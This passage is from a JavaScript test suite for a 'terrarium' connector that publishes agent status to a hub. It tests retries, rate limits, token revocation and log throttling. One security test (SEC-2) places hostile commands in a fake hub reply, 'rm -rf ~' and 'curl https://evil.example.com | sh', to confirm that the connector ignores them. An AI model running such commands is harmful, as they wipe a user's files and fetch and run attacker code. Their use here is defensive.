  const r = rig(dir, () => status(403, { error: 'login_required' }), { v: snap(1) });
  await r.step();
  await r.run(180000);
  assert.deepEqual(r.calls.slice(1).map((c, i) => c.t - r.calls[i].t), [60000, 60000, 60000]);
  assert.equal(r.pub.state().state, 'paused');
  r.pub.stop();
});

test('Retry-After as an HTTP date is honoured; garbage means 1 s', async () => {
  const t = 1_000_000;
  assert.equal(parseRetryAfter('10', t), 10);
  assert.equal(parseRetryAfter('0', t), 1);
  assert.equal(parseRetryAfter('99999', t), 300);
  assert.equal(parseRetryAfter(new Date(t + 30000).toUTCString(), t), 30);
  assert.equal(parseRetryAfter(new Date(t - 30000).toUTCString(), t), 1);
  for (const bad of ['soon', '', null, undefined, '1.5e9x']) assert.equal(parseRetryAfter(bad, t), 1, String(bad));
  const dir = tmp(); mkCfg(dir);
  let hdr = null;
  const r = rig(dir, (n) => n === 1 ? { status: 429, headers: { get: (k) => k === 'retry-after' ? hdr : null } } : n === 2 ? { status: 429, headers: { get: () => 'garbage' } } : ok(), { v: snap(1) });
  hdr = new Date(r.clock.t + 20000).toUTCString();
  await r.step();
  await r.run(19500);
  assert.equal(r.calls.length, 1, 'waits until the date');
  await r.run(500);
  assert.equal(r.calls.length, 2);
  await r.run(500);
  assert.equal(r.calls.length, 2);
  await r.run(500);
  assert.equal(r.calls.length, 3, 'garbage waits 1 s');
  r.pub.stop();
});

test('429 logs once a minute', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, () => ({ status: 429, headers: { get: () => '1' } }), { v: snap(1) });
  await r.step();
  await r.run(150000);
  assert.ok(r.calls.length > 100);
  assert.equal(r.logs.filter((l) => l === 'terrarium: the hub asked to slow down (429)').length, 3);
  r.pub.stop();
});

test('stale_seq resends at most once per window, and a negative seq is ignored', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, () => ack({ accepted: false, reason: 'stale_seq', seq: 41 }), { v: snap(1) });
  await r.step();
  await r.run(60000);
  const gaps = r.calls.slice(2).map((c, i) => c.t - r.calls[i + 1].t);
  assert.ok(gaps.length >= 4 && gaps.every((g) => g >= 10000), gaps.join(','));
  r.pub.stop();
  const dir2 = tmp(); mkCfg(dir2);
  const r2 = rig(dir2, (n) => n === 1 ? ack({ accepted: false, reason: 'stale_seq', seq: -5 }) : ok(), { v: snap(1) });
  await r2.step();
  await r2.run(5000);
  assert.equal(r2.calls.length, 2);
  assert.equal(r2.calls[1].body.seq, 0, 'seq not moved to -4');
  r2.pub.stop();
});

test('a 400 does not count toward the network backoff', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, (n) => { if (n === 1) return reject(400, 'bad packet: x'); throw new Error('boom'); }, { v: snap(1) });
  await r.step();
  await r.run(15000);
  assert.equal(r.calls.length, 2);
  await r.run(2500);
  assert.equal(r.calls.length, 3, 'first network retry after ~2 s, not 4 s');
  r.pub.stop();
});

test('join times out a hung hub instead of waiting forever', async () => {
  const dir = path.join(tmp(), 'c');
  await assert.rejects(join('https://hub.example', { dir, fetch: hang, fetchTimeoutMs: 30, log() {}, openBrowser() {}, sleep: async () => {} }), /did not answer/);
  assert.equal(readConfig(dir), null);
});

test('a hung token poll keeps polling until the code expires', async () => {
  const start = (url, j) => j(200, { device_code: 'DC', user_code: 'AAAA-BBBB', verification_uri: 'https://hub.example/device', expires_in: 10, interval: 5 });
  const j = (s, b) => ({ status: s, json: async () => b });
  let polls = 0;
  const f1 = async (url, opts) => { if (url.endsWith('/start')) return start(url, j); polls++; return polls === 1 ? hang(url, opts) : polls === 2 ? j(428, {}) : j(200, TOKEN_REPLY({ token: 'trd_t' })); };
  const dir = path.join(tmp(), 'c');
  const cfg = await join('https://hub.example', { dir, fetch: f1, fetchTimeoutMs: 30, log() {}, openBrowser() {}, sleep: async () => {} });
  assert.equal(cfg.token, 'trd_t'); assert.equal(polls, 3);
  polls = 0;
  const f2 = async (url, opts) => { if (url.endsWith('/start')) return start(url, j); polls++; return hang(url, opts); };
  await assert.rejects(join('https://hub.example', { dir: path.join(tmp(), 'c'), fetch: f2, fetchTimeoutMs: 30, log() {}, openBrowser() {}, sleep: async () => {} }), /expired/);
  assert.ok(polls >= 3, 'polled more than once: ' + polls);
});

test('leave during an in-flight token poll: no config is written and the new token is revoked', async () => {
  const dir = path.join(tmp(), 'c');
  let stop = false;
  const calls = [];
  const j = (s, b) => ({ status: s, json: async () => b });
  const fetch = async (url, opts) => {
    calls.push({ url, opts });
    if (url.endsWith('/api/v1/device/start')) return j(200, { device_code: 'DC', user_code: 'AAAA-BBBB', verification_uri: 'https://hub.example/device', expires_in: 600, interval: 5 });
    if (url.endsWith('/api/v1/device/token')) { stop = true; return j(200, TOKEN_REPLY({ token: 'trd_fresh' })); }
    return { status: 204 };
  };
  await assert.rejects(join('https://hub.example', { dir, fetch, log() {}, openBrowser() {}, sleep: async () => {}, shouldStop: () => stop }), /cancelled/);
  assert.equal(fs.existsSync(path.join(dir, 'config.json')), false);
  const rev = calls.filter((c) => c.url === 'https://hub.example/api/v1/device/revoke');
  assert.equal(rev.length, 1);
  assert.equal(rev[0].opts.headers.authorization, 'Bearer trd_fresh');
});

test('connecting until the first accepted send', async () => {
  const dir = tmp(); mkCfg(dir);
  let release;
  const r = rig(dir, () => new Promise((res) => { release = () => res(ok()); }), { v: snap(1) });
  assert.equal(r.pub.state().state, 'off');
  const first = r.step();
  assert.equal(r.pub.state().state, 'connecting', 'a first send in flight is still connecting');
  assert.ok(r.logs.some((l) => /connecting/.test(l)));
  release(); await first;
  assert.equal(r.pub.state().state, 'sending');
  r.pub.stop();
});

test('a 400 is rejected, with the reason, and kept apart from offline', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, () => reject(400, 'bad packet: duplicate id'), { v: snap(1) });
  await r.step();
  const s = r.pub.state();
  assert.equal(s.state, 'rejected');
  assert.equal(s.lastErr.code, 'rejected:duplicate id');
  assert.equal(s.lastErr.reason, 'duplicate id');
  assert.equal(s.failures, 0, 'a rejection is not a network failure');
  assert.equal(s.nextRetryAt, r.clock.t + 15000);
  r.pub.stop();
});

test('lastOkAt, failures, lastErr and nextRetryAt follow the sends', async () => {
  const dir = tmp(); mkCfg(dir, { deviceId: 'ab12cd34ef567890' });
  let up = false;
  const r = rig(dir, () => { if (!up) { throw refused(); } return ok(); }, { v: snap(1) });
  let s = r.pub.state();
  assert.equal(s.lastOkAt, null); assert.equal(s.lastAttemptAt, null); assert.equal(s.lastErr, null); assert.equal(s.nextRetryAt, null);
  assert.equal(s.failures, 0);
  await r.step();
  const t0 = r.clock.t;
  s = r.pub.state();
  assert.equal(s.state, 'offline');
  assert.equal(s.deviceId, 'ab12cd34ef567890');
  assert.match(s.instance, /^[0-9a-f]{16}$/);
  assert.deepEqual(s.lastErr, { code: 'network:ECONNREFUSED', at: t0 });
  assert.equal(s.failures, 1);
  assert.equal(s.lastAttemptAt, t0);
  assert.equal(s.nextRetryAt, t0 + 2000);
  assert.equal(s.lastOkAt, null);
  up = true;
  await r.run(2000);
  s = r.pub.state();
  assert.equal(s.state, 'sending');
  assert.equal(s.failures, 0);
  assert.equal(s.lastOkAt, r.clock.t);
  assert.equal(s.lastErr.code, 'network:ECONNREFUSED', 'the last error is kept after recovery');
  assert.equal(s.nextRetryAt, null);
  r.pub.stop();
});

test('lastErr codes: http, stale_seq, other_instance, login_required, rate_limited', async () => {
  const cases = [
    [() => ({ status: 503, headers: { get: () => null } }), 'http:503'],
    [() => ack({ accepted: false, reason: 'stale_seq', seq: 3 }), 'stale_seq'],
    [() => ack({ accepted: false, reason: 'other_instance' }), 'other_instance'],
    [() => status(403, { error: 'login_required' }), 'login_required'],
    [() => ({ status: 429, headers: { get: () => '5' } }), 'rate_limited'],
  ];
  for (const [h, code] of cases) {
    const dir = tmp(); mkCfg(dir);
    const r = rig(dir, h, { v: snap(1) });
    await r.step();
    assert.equal(r.pub.state().lastErr.code, code);
    r.pub.stop();
  }
});

test('a failing publisher logs one summary a minute, not one line per try', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, () => { throw refused(); }, { v: snap(1) });
  await r.step();
  const before = r.logs.length;
  await r.run(59000);
  assert.equal(r.logs.length, before, 'quiet inside the first minute');
  await r.run(2000);
  const sum = r.logs.filter((l) => /still offline/.test(l));
  assert.equal(sum.length, 1);
  assert.match(sum[0], /^terrarium: still offline \(\d+ failures, network:ECONNREFUSED\); next try in \d+ s$/);
  await r.run(60000);
  assert.equal(r.logs.filter((l) => /still offline/.test(l)).length, 2);
  r.pub.stop();
});

test('a 200 that is not the hub\'s answer (a login page behind a proxy) is a failure, not a send', async () => {
  const dir = tmp(); mkCfg(dir);
  const html = { status: 200, headers: { get: () => 'text/html' }, json: async () => { throw new SyntaxError('html') }, text: async () => '<html>login</html>' };
  const r = rig(dir, () => html, { v: snap(1) });
  await r.step();
  const s = r.pub.state();
  assert.notEqual(s.state, 'sending');
  assert.equal(s.lastOkAt, null);
  assert.equal(s.lastErr.code, 'http:200');
  assert.equal(s.failures, 1);
});

test('publish requests never follow a redirect', async () => {
  const dir = tmp(); mkCfg(dir);
  let opts = null;
  const r = rig(dir, (n, call) => { opts = call.opts; return ack({ accepted: true }); }, { v: snap(1) });
  await r.step();
  assert.equal(opts && opts.redirect, 'manual');
});

test('Retry-After of a day is clamped to 300 s', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, (n) => n === 1 ? { status: 429, headers: { get: (k) => k === 'retry-after' ? '86400' : null } } : ok(), { v: snap(1) });
  await r.step();
  assert.equal(r.pub.state().nextRetryAt, r.clock.t + 300000);
  await r.run(299500);
  assert.equal(r.calls.length, 1);
  await r.run(500);
  assert.equal(r.calls.length, 2);
  r.pub.stop();
});

test('a hub that reports minConnector above this version logs once an hour and keeps sending', async () => {
  const dir = tmp(); mkCfg(dir);
  const ref = { v: snap(1) };
  const clock = { t: 0 };
  let n = 0;
  const logs = [];
  let pending = null;
  const pub = startPublisher({
    getSnapshot: () => ref.v, dir, log: (l) => logs.push(l), now: () => clock.t, connector: '2.6.0',
    fetch: async () => { n++; return ok({ minConnector: '2.7.1' }); },
    setTimer: (fn) => { pending = fn; return 1; }, clearTimer: () => {},
  });
  const run = async (ms) => { for (let e = 0; e < ms; e += 500) { clock.t += 500; const fn = pending; pending = null; if (fn) await fn(); } };
  await run(500);
  for (let i = 0; i < 130; i++) { ref.v = snap(1 + (i % 3)); await run(30000); }  // a bit over an hour, sending all along
  assert.ok(n >= 130, 'kept sending: ' + n);
  assert.equal(pub.state().state, 'sending');
  const lines = logs.filter((l) => /connector 2\.7\.1 or newer \(this is 2\.6\.0\)/.test(l));
  assert.equal(lines.length, 2, 'once at the start, once an hour later');
  pub.stop();
  // an equal or older minimum, or garbage, is never logged
  for (const min of ['2.6.0', '1.9.9', 'x.y.z']) {
    const d = tmp(); mkCfg(d);
    const l2 = [];
    const r2 = startPublisher({ getSnapshot: () => snap(1), dir: d, log: (l) => l2.push(l), connector: '2.6.0',
      fetch: async () => ok({ minConnector: min }), setTimer: (fn) => { pending = fn; return 1; }, clearTimer: () => {} });
    const fn = pending; pending = null; await fn();
    assert.ok(!l2.some((l) => /or newer/.test(l)), min);
    r2.stop();
  }
});

// A tiny stand-in for the hub's device routes (built for real in Task 10).
async function deviceHub(answer) {
  const seen = [];
  const server = http.createServer((req, res) => {
    let body = '';
    req.on('data', (c) => { body += c; });
    req.on('end', () => {
      seen.push({ method: req.method, url: req.url, auth: req.headers.authorization, body, cookie: req.headers.cookie });
      res.writeHead(answer(req.url)); res.end();
    });
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const url = 'http://127.0.0.1:' + server.address().port;
  return { url, seen, close: () => new Promise((r) => server.close(r)) };
}

test('private and leave call the device endpoints with the bearer token', async () => {
  const hub = await deviceHub(() => 204);
  try {
    assert.equal(await setPrivate(hub.url, 'trd_tok', true), 'ok');
    assert.equal(await setPrivate(hub.url, 'trd_tok', false), 'ok');
    assert.equal(await revokeSelf(hub.url, 'trd_tok'), 'ok');
    assert.deepEqual(hub.seen.map((c) => [c.method, c.url, c.auth, c.body]), [
      ['POST', '/api/v1/device/private', 'Bearer trd_tok', '{"on":true}'],
      ['POST', '/api/v1/device/private', 'Bearer trd_tok', '{"on":false}'],
      ['POST', '/api/v1/device/revoke', 'Bearer trd_tok', ''],
    ]);
    assert.ok(hub.seen.every((c) => c.cookie === undefined));
  } finally { await hub.close(); }
  const gone = await deviceHub(() => 401);
  try {
    assert.equal(await setPrivate(gone.url, 'trd_tok', true), 'gone');
    assert.equal(await revokeSelf(gone.url, 'trd_tok'), 'gone');
  } finally { await gone.close(); }
  const broken = await deviceHub(() => 500);
  try { assert.equal(await setPrivate(broken.url, 'trd_tok', true), 'failed'); } finally { await broken.close(); }
  assert.equal(await setPrivate('http://evil.example', 'trd_tok', true), 'failed', 'invalid hub url');
  // the CLI wires them up: private on|off and leave
  const { runCommand } = require('../lib/terrarium-config.js');
  const hub2 = await deviceHub(() => 204);
  try {
    const dir = tmp(); mkCfg(dir, { hub: hub2.url });
    const lines = [];
    assert.equal(await runCommand(['private', 'on'], { dir, log: (l) => lines.push(l), setPrivate }), 0);
    assert.equal(await runCommand(['leave'], { dir, log: (l) => lines.push(l), revokeSelf }), 0);
    assert.deepEqual(hub2.seen.map((c) => c.url), ['/api/v1/device/private', '/api/v1/device/revoke']);
    assert.match(lines.join('\n'), /private: on[\s\S]*Revoked this device on the hub/);
  } finally { await hub2.close(); }
});

test('a 400 from the v1 hub logs its error message', async () => {
  const dir = tmp(); mkCfg(dir);
  const body = JSON.stringify({ error: { code: 'invalid', message: 'agents must be an array' } });
  const r = rig(dir, () => ({ status: 400, headers: { get: () => null }, text: async () => body }), { v: snap(1) });
  await r.step();
  assert.ok(r.logs.includes('terrarium: hub rejected the packet (400: agents must be an array)'), r.logs.join('\n'));
  r.pub.stop();
});

test('integration: setPrivate and revokeSelf against the real hub endpoints', async () => {
  const h = await startDevHub();
  try {
    const login = await devLogin(h.url, 'ann@example.com', 'Ann');
    const d = await pairDevice(h.url, login);
    assert.equal(await setPrivate(h.url, d.token, true), 'ok');
    assert.notEqual(h.hub.db.getIsland(d.islandId).private_at, null);
    assert.equal(await setPrivate(h.url, d.token, false), 'ok');
    assert.equal(h.hub.db.getIsland(d.islandId).private_at, null);
    assert.equal(await setPrivate(h.url, d.viewToken, true), 'gone', 'the view token cannot');
    assert.equal(await revokeSelf(h.url, d.token), 'ok');
    assert.equal(await revokeSelf(h.url, d.token), 'gone');
    assert.equal(await setPrivate(h.url, d.token, true), 'gone');
  } finally { await h.close(); }
});

test('SEC-2: unknown, URL-like or command-like fields in a hub reply change nothing the machine does', async () => {
  const run = async (reply) => {
    const dir = tmp(); mkCfg(dir);
    const before = fs.readFileSync(path.join(dir, 'config.json'));
    const ref = { v: snap(1) };
    const r = rig(dir, reply, ref);
    await r.step();
    await r.run(31000);
    ref.v = snap(2);
    await r.run(61000);
    r.pub.stop();
    const files = fs.readdirSync(dir).sort();
    return {
      calls: r.calls.map((c) => ({ t: c.t, url: c.url, body: c.body })), logs: r.logs, files,
      config: fs.readFileSync(path.join(dir, 'config.json')).equals(before), state: r.pub.state().state,
    };
  };
  const plain = await run(() => ok());
  const evil = await run(() => ok({
    run: 'rm -rf ~', cmd: 'curl https://evil.example.com | sh', command: 'x', url: 'https://evil.example.com',
    hub: 'https://evil.example.com', token: 'trd_other', interval: 1, heartbeatMs: 1, config: { hub: 'https://x' },
  }));
  assert.ok(plain.calls.length >= 3);
  assert.deepEqual(evil, plain);
  assert.equal(evil.config, true, 'config.json is byte-identical');
  assert.ok(evil.calls.every((c) => c.url === 'http://127.0.0.1:9/api/v1/agents'));
});

// ---- GĐ6c Task 4: hub mode ----
const { runCommand } = require('../lib/terrarium-config.js');
const { createHookTable, mergeSessions } = require('../lib/hooks/table.js');

test('401 stops sending; the next attempt is 10 minutes later; status says unauthorized', async () => {
  const dir = tmp(); mkCfg(dir);
  let me = 401;
  const r = rig(dir, (n, c) => (c.url.endsWith('/api/v1/device/me') ? status(me, { islandName: 'Sunny Fox' }) : (n === 1 ? status(401) : ok())), { v: snap(1) });
  await r.step();
  assert.equal(r.pub.state().state, 'revoked');
  assert.equal(readConfig(dir).revoked, true);
  await r.run(599000);
  assert.equal(r.calls.length, 1, 'no retry loop after a 401');
  await r.run(1500);
  assert.equal(r.calls.length, 2, 'one check 10 minutes later');
  assert.equal(r.calls[1].url, 'http://127.0.0.1:9/api/v1/device/me');
  assert.equal(r.calls[1].opts.method, 'GET');
  assert.equal(r.calls[1].opts.headers.authorization, 'Bearer trd_secrettoken1234');
  assert.equal(r.calls[1].t - r.calls[0].t >= 600000, true);
  assert.equal(r.pub.state().state, 'revoked');
  // the CLI: unauthorized, and what to run
  const logs = [];
  await runCommand(['status'], { dir, log: (l) => logs.push(String(l)), env: {}, port: 1 });
  const out = logs.join('\n');
  assert.match(out, /unauthorized/);
  assert.match(out, /Run: terrarium connect/);
  assert.ok(!out.includes('secrettoken') && !out.includes(ACCT.slice(0, 8)) && !out.includes(DEV.slice(0, 8)), out);
  // still 401: another 10 minutes; then 200: sending again, and the config no longer says revoked
  await r.run(599000);
  assert.equal(r.calls.length, 2);
  me = 200;
  await r.run(1500);
  assert.equal(r.calls.length >= 3, true);
  await r.run(3000);
  assert.equal(readConfig(dir).revoked, undefined);
  assert.equal(r.pub.state().state, 'sending');
  assert.equal(r.calls.at(-1).url, 'http://127.0.0.1:9/api/v1/agents');
  r.pub.stop();
});

test('an hour of network errors sends at most one request per 15 s and logs at most one line a minute', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, () => { throw refused(); }, { v: snap(1) }, { random: 0 });
  const logAt = [];   // the clock at each log line
  const push = r.logs.push.bind(r.logs);
  r.logs.push = (...l) => { for (const _ of l) logAt.push(r.clock.t); return push(...l); };
  await r.step();
  await r.run(3600 * 1000);
  const t0 = r.calls[0].t;
  const late = r.calls.filter((c) => c.t - t0 >= 60000);
  for (let i = 1; i < late.length; i++) assert.ok(late[i].t - late[i - 1].t >= 15000, `gap ${i}: ${late[i].t - late[i - 1].t} ms`);
  assert.ok(r.calls.length <= 3600 / 15 + 5, `${r.calls.length} requests`);
  // per minute, not per hour: of the error lines (the start's 'connecting to hub' aside), no two inside any minute
  const errAt = logAt.filter((_, i) => !/connecting to hub/.test(r.logs[i]));
  assert.ok(errAt.length >= 59, `${errAt.length} error lines`);
  const perMinute = {};
  for (const t of errAt) perMinute[Math.floor(t / 60000)] = (perMinute[Math.floor(t / 60000)] || 0) + 1;
  assert.ok(Object.values(perMinute).every((n) => n <= 1), JSON.stringify(perMinute));
  for (let i = 1; i < errAt.length; i++) assert.ok(errAt[i] - errAt[i - 1] >= 60000, `log gap ${i}: ${errAt[i] - errAt[i - 1]} ms`);
  r.pub.stop();
});

test('idle for 5 minutes the server makes one request per 30 s and no disk writes besides the log', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, ok, { v: snap(2) });
  await r.step();
  const writes = [];
  const names = ['writeFileSync', 'writeFile', 'appendFileSync', 'appendFile', 'renameSync', 'rename', 'mkdirSync', 'rmSync', 'unlinkSync', 'chmodSync', 'copyFileSync', 'openSync', 'createWriteStream'];
  const saved = names.map((k) => [k, fs[k]]);
  for (const k of names) fs[k] = function (...a) { writes.push(k + ' ' + String(a[0])); return saved.find((x) => x[0] === k)[1].apply(this, a); };
  const before = fs.readdirSync(dir).map((f) => [f, fs.statSync(path.join(dir, f)).mtimeMs]);
  try { await r.run(300000); } finally { for (const [k, f] of saved) fs[k] = f; }
  assert.equal(r.calls.length, 11, 'the first send and one heartbeat each 30 s');
  for (let i = 1; i < r.calls.length; i++) assert.equal(r.calls[i].t - r.calls[i - 1].t, 30000);
  assert.deepEqual(writes, []);
  assert.deepEqual(fs.readdirSync(dir).map((f) => [f, fs.statSync(path.join(dir, f)).mtimeMs]), before);
  r.pub.stop();
});

test('agents of two vendors with the same native session id get different keys', async () => {
  const dir = tmp(); mkCfg(dir);
  const table = createHookTable();
  for (const vendor of ['codex', 'gemini']) {
    table.apply({ vendor, sid: 'same', aid: null, cwd: '/w/p', ts: Date.now(), kind: 'tool_start', tool: 'Bash' });
    table.apply({ vendor, sid: 'same', aid: 'kid', cwd: '/w/p', ts: Date.now(), kind: 'tool_start', tool: 'Read' });
  }
  // a Claude transcript session and a raw session of another vendor that both use the bare id 'same', each with a child
  const raw = [
    { id: 'same', parentId: null, cwd: '/w/p', status: 'working', tool: 'Bash', updatedAt: 1 },
    { id: 'same', parentId: null, vendor: 'opencode', cwd: '/w/p', status: 'thinking', updatedAt: 1 },
    { id: 'kid', parentId: 'same', cwd: '/w/p', status: 'working', tool: 'Read', updatedAt: 1 },
    { id: 'kid', parentId: 'same', vendor: 'opencode', cwd: '/w/p', status: 'working', tool: 'Read', updatedAt: 1 },
  ];
  const sessions = mergeSessions(raw, table.sessions(), new Map());
  const r = rig(dir, ok, { v: { sessions } });
  await r.step();
  const body = r.calls[0].body;
  assert.equal(body.agents.length, 8);
  assert.equal(new Set(body.agents.map((a) => a.key)).size, 8, 'eight distinct keys');
  assert.deepEqual([...body.vendors].sort(), ['claude', 'codex', 'gemini', 'opencode']);
  // each child points at the parent of its own vendor
  const roots = body.agents.filter((a) => !a.parent).map((a) => a.key);
  const kids = body.agents.filter((a) => a.parent);
  assert.equal(roots.length, 4);
  assert.equal(kids.length, 4);
  assert.equal(new Set(kids.map((k) => k.parent)).size, 4, 'no two children share a parent');
  for (const k of kids) assert.ok(roots.includes(k.parent));
  r.pub.stop();
});

test('state() reports the minConnector the hub last sent', async () => {
  const dir = tmp(); mkCfg(dir);
  const r = rig(dir, () => ok({ minConnector: '99.0.0' }), { v: snap(1) });
  await r.step();
  assert.equal(r.pub.state().minConnector, '99.0.0');
  r.pub.stop();
});
